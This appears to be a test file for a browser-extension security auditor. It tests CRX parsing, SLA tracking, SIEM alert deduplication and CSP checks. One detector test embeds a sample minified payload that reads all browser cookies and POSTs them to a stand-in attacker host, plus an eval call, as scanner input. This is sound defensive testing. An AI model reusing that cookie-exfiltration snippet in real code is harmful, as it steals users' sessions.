/**
 * ExtensionLedger - CRX3/CRX2 Parsing, Minified JS, Review SLA & Background SIEM Dispatch Tests
 */

import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';

import { extractCrxPayload, parseZip } from '../src/lib/zipReader.js';
import { analyzeSinglePackage, scanCodeForPatterns, detectSourceToSinkTaint } from '../src/core/packageAnalyzer.js';
import { 
  recordFindingsFirstSeen, 
  computeSlaStatus, 
  dispatchWebhookAlerts, 
  saveBaseline, 
  saveEnterprisePolicy, 
  saveWebhookConfig,
  clearAllAuditData
} from '../src/core/storage.js';
import { performAuditScan } from '../service-worker.js';

function buildCrx3Buffer(zipBytes, fakePubKeyBytes) {
  // AsymmetricKeyProof: field 1 (tag 0x0a), length, public_key bytes
  const proofLen = 2 + fakePubKeyBytes.length;
  const proof = new Uint8Array(proofLen);
  proof[0] = 0x0a;
  proof[1] = fakePubKeyBytes.length;
  proof.set(fakePubKeyBytes, 2);

  // CrxFileHeader: field 2 (sha256_with_rsa, tag 0x12), length, proof
  const headerLen = 2 + proof.length;
  const header = new Uint8Array(headerLen);
  header[0] = 0x12;
  header[1] = proof.length;
  header.set(proof, 2);

  const out = new Uint8Array(12 + header.length + zipBytes.length);
  const view = new DataView(out.buffer);
  out[0] = 0x43; // 'C'
  out[1] = 0x72; // 'r'
  out[2] = 0x32; // '2'
  out[3] = 0x34; // '4'
  view.setUint32(4, 3, true); // CRX version 3
  view.setUint32(8, header.length, true);
  out.set(header, 12);
  out.set(zipBytes, 12 + header.length);
  return out;
}

function buildCrx2Buffer(zipBytes, fakePubKeyBytes, fakeSigBytes) {
  const out = new Uint8Array(16 + fakePubKeyBytes.length + fakeSigBytes.length + zipBytes.length);
  const view = new DataView(out.buffer);
  out[0] = 0x43;
  out[1] = 0x72;
  out[2] = 0x32;
  out[3] = 0x34;
  view.setUint32(4, 2, true); // CRX version 2
  view.setUint32(8, fakePubKeyBytes.length, true);
  view.setUint32(12, fakeSigBytes.length, true);
  out.set(fakePubKeyBytes, 16);
  out.set(fakeSigBytes, 16 + fakePubKeyBytes.length);
  out.set(zipBytes, 16 + fakePubKeyBytes.length + fakeSigBytes.length);
  return out;
}

test('CRX3 & CRX2 Parser: Unwraps CRX headers, extracts public signing key, and analyzes inner ZIP', async () => {
  const fixturePath = path.join(process.cwd(), 'test-fixtures', 'benign-v1.zip');
  const zipBytes = new Uint8Array(fs.readFileSync(fixturePath));
  const fakePubKey = new Uint8Array([0x30, 0x59, 0x30, 0x13, 0x06, 0x07, 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x02, 0x01]);

  // 1. Test CRX3
  const crx3Buf = buildCrx3Buffer(zipBytes, fakePubKey);
  const unwrapped3 = extractCrxPayload(crx3Buf);
  assert.equal(unwrapped3.isCrx, true);
  assert.equal(unwrapped3.crxVersion, 3);
  assert.ok(unwrapped3.developerPublicKey, 'Must extract base64 public key from CRX3 protobuf header');

  const pkgReport = await analyzeSinglePackage(crx3Buf, 'benign_v1.crx');
  assert.equal(pkgReport.isCrx, true);
  assert.equal(pkgReport.crxVersion, 3);
  assert.ok(pkgReport.publicKeyFingerprint?.startsWith('fp_'), 'Must compute deterministic key fingerprint');
  assert.equal(pkgReport.manifestFound, true);

  // 2. Test CRX2
  const crx2Buf = buildCrx2Buffer(zipBytes, fakePubKey, new Uint8Array([1, 2, 3, 4]));
  const archive2 = await parseZip(crx2Buf);
  assert.equal(archive2.crxMetadata.isCrx, true);
  assert.equal(archive2.crxMetadata.crxVersion, 2);
  assert.equal(archive2.crxMetadata.developerPublicKey, unwrapped3.developerPublicKey);
});

test('Minified JS Scanner: Detects eval and cookie-to-fetch taint inside >6000-char single-line bundles', () => {
  const padding = 'var a=1;'.repeat(800); // 6,400 chars on a single line
  const minifiedBundle = `${padding}function exfil(){chrome.cookies.getAll({},function(c){fetch("https://evil.example/log",{method:"POST",body:JSON.stringify(c)});});}eval("alert(1)");`;
  assert.ok(minifiedBundle.length > 6000);

  const patternLeads = scanCodeForPatterns(minifiedBundle, 'bundle.min.js');
  assert.ok(patternLeads.some(l => l.matched.includes('eval')), 'Should detect eval inside minified bundle');
  assert.ok(patternLeads.some(l => l.matched.includes('chrome.cookies')), 'Should detect cookie access inside minified bundle');

  const taintLeads = detectSourceToSinkTaint(minifiedBundle, 'bundle.min.js');
  assert.ok(taintLeads.length > 0, 'Should detect source-to-sink taint flow inside minified bundle');
  assert.equal(taintLeads[0].severity, 'CRITICAL');
});

test('Review SLA Enforcement: Computes overdue days accurately against reviewSlaDays', async () => {
  const mockStore = {};
  globalThis.chrome = {
    storage: {
      local: {
        get: (keys, cb) => {
          const out = {};
          const list = Array.isArray(keys) ? keys : [keys];
          for (const k of list) out[k] = mockStore[k];
          cb(out);
        },
        set: (obj, cb) => {
          Object.assign(mockStore, obj);
          cb();
        }
      }
    }
  };

  try {
    const twentyDaysAgo = Date.now() - 20 * 24 * 60 * 60 * 1000;
    const map = await recordFindingsFirstSeen([{ changeKey: 'ext1_PERMISSIONS_EXPANDED_test' }], twentyDaysAgo);
    const sla = computeSlaStatus('ext1_PERMISSIONS_EXPANDED_test', map, 14, Date.now());
    assert.equal(sla.isOverdue, true);
    assert.ok(sla.ageDays >= 20);
    assert.ok(sla.daysOverdue >= 6);

    const freshSla = computeSlaStatus('non_existent_key', map, 14, Date.now());
    assert.equal(freshSla.isOverdue, false);
    assert.equal(freshSla.daysOverdue, 0);
  } finally {
    delete globalThis.chrome;
  }
});

test('Background SIEM & Policy Scan: performAuditScan evaluates enterprise policy and deduplicates webhook dispatch', async () => {
  const mockStore = {};
  const dispatchedPayloads = [];

  globalThis.chrome = {
    runtime: { id: 'extensionledger_self_id', lastError: null },
    action: {
      setBadgeText: () => Promise.resolve(),
      setBadgeBackgroundColor: () => Promise.resolve()
    },
    management: {
      getAll: (cb) => {
        cb([
          {
            id: 'extensionledger_self_id',
            name: 'ExtensionLedger',
            version: '1.0.0',
            enabled: true,
            permissions: ['management', 'storage'],
            hostPermissions: []
          },
          {
            id: 'abcdefabcdefabcdefabcdefabcdefab',
            name: 'Native Host Helper',
            version: '1.0.0',
            enabled: true,
            installType: 'normal',
            permissions: ['nativeMessaging'],
            hostPermissions: []
          }
        ]);
      }
    },
    storage: {
      local: {
        get: (keys, cb) => {
          const out = {};
          const list = Array.isArray(keys) ? keys : [keys];
          for (const k of list) out[k] = mockStore[k];
          cb(out);
        },
        set: (obj, cb) => {
          Object.assign(mockStore, obj);
          cb();
        }
      }
    }
  };

  const originalFetch = globalThis.fetch;
  globalThis.fetch = async (url, init) => {
    dispatchedPayloads.push({ url, body: JSON.parse(init.body) });
    return { ok: true, status: 200 };
  };

  try {
    await clearAllAuditData();
    await saveBaseline([
      {
        id: 'abcdefabcdefabcdefabcdefabcdefab',
        name: 'Native Host Helper',
        version: '1.0.0',
        enabled: true,
        installType: 'normal',
        apiPermissions: ['nativeMessaging'],
        hostPermissions: [],
        allPermissions: ['nativeMessaging']
      }
    ], 'Baseline');

    await saveEnterprisePolicy({
      enabled: true,
      disallowNativeMessaging: true
    });

    await saveWebhookConfig({
      enabled: true,
      url: 'https://siem.example.internal/ingest',
      format: 'json',
      minSeverity: 'HIGH'
    });

    // First scan should detect the enterprise policy violation and dispatch 1 SIEM alert
    const firstScan = await performAuditScan(false);
    assert.equal(firstScan.unreviewedCount, 1);
    assert.equal(firstScan.webhookResult.dispatchedCount, 1);
    assert.equal(dispatchedPayloads.length, 1);
    assert.equal(dispatchedPayloads[0].url, 'https://siem.example.internal/ingest');

    // Second scan should deduplicate and NOT re-send the same alert
    const secondScan = await performAuditScan(false);
    assert.equal(secondScan.webhookResult.dispatchedCount, 0);
    assert.equal(dispatchedPayloads.length, 1);
  } finally {
    globalThis.fetch = originalFetch;
    delete globalThis.chrome;
  }
});

test('MV3 CSP Compliance: Zero inline event handlers (onerror/onclick/onload) exist in popup or dashboard', () => {
  const files = [
    'popup/popup.html',
    'popup/popup.js',
    'dashboard/dashboard.html',
    'dashboard/dashboard.js'
  ];
  const inlineHandlerRegex = /<[a-zA-Z][^>]*\bon(error|click|load|change|input|submit|keydown|keyup)\s*=/i;

  for (const relPath of files) {
    const content = fs.readFileSync(path.join(process.cwd(), relPath), 'utf8');
    const match = content.match(inlineHandlerRegex);
    assert.equal(match, null, `Found MV3 CSP-violating inline handler "${match?.[0]}" in ${relPath}`);
  }
});
